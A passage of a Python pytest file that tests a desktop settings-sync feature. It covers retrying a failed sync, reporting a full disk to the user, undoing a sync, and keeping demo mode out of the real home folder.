        app.setEnabled("fedora-glass", False)
    for key, value in KEYS.items():
        app.setValue("trayicons", key, value)
    until(app, lambda: laptop.heard().get(("trayicons", "icon-contrast")) == 10)
    put_on = []
    monkeypatch.setattr(app, "whole_glass_look", lambda: put_on.append(True))
    for key in KEYS:
        app._stores["trayicons"].settings.reset(key)
    until(app, lambda: app.same["why"] == "wiped")
    app.sameStart("theirs")
    until(app, lambda: app.same["mode"] == "on")
    assert app.values["trayicons"]["icon-size"] == 30 and put_on == [True] * on


@pytest.mark.parametrize("how", ["full", "busy"])
def test_a_start_that_fails_can_be_tried_again(app, monkeypatch, how):
    laptop = Laptop(samefolder.choose(str(app.sync)))
    laptop.says("fedora-glass", "frost", 0.9)
    app._same.picked(str(app.sync))
    until(app, lambda: app.same["mode"] == "asking")
    was, fixed = app.values["fedora-glass"]["frost"], broken(monkeypatch, how)
    app.sameStart("theirs")
    until(app, lambda: app.same["error"] != "")
    fixed()
    assert app.same["mode"] == "asking" and app.started == [] and not (app._same.state_dir / samefolder.STATE).exists()
    app.sameSuggest()                               # the sheet opens again: the same question
    settle(app)
    assert app.same["mode"] == "asking" and app.same["names"] == "laptop"
    app.sameStart("theirs")
    until(app, lambda: app.same["mode"] == "on")
    assert app.values["fedora-glass"]["frost"] == 0.9 and app.started == [("This computer now matches laptop", True)]
    app.sameUndoStart()                             # to what was here before the first try
    until(app, lambda: app.same["mode"] == "off" and app.values["fedora-glass"]["frost"] == was)


def test_a_problem_is_said_and_the_next_look_works(joined, monkeypatch):
    app, laptop = joined
    real = samefolder.Session.close

    def full(self, **kw):
        real(self, save=False)
        raise OSError(28, "No space left on device")
    monkeypatch.setattr(samefolder.Session, "close", full)
    app.setValue("fedora-glass", "frost", 0.25)
    until(app, lambda: app.same["error"] != "")
    assert app.same["error"] == "There’s no space left on your disk."
    monkeypatch.setattr(samefolder.Session, "close", real)
    app.sameSuggest()
    until(app, lambda: app.same["error"] == "")
    assert laptop.heard()["fedora-glass", "frost"] == 0.25


def test_the_demo_never_looks_in_your_home_folder(app, env):  # noqa: F811
    assert str(app._same.state_dir).startswith(str(env)) and str(app._same.home).startswith(str(env))
    real = make(env, demo_mode=False)
    assert real._same.home == Path.home() and real._same.state_dir == env / "state"


def test_a_setup_file_isnt_changed_by_what_is_paused():
    assert setupfile.is_state("clipperino", "pause-recording")
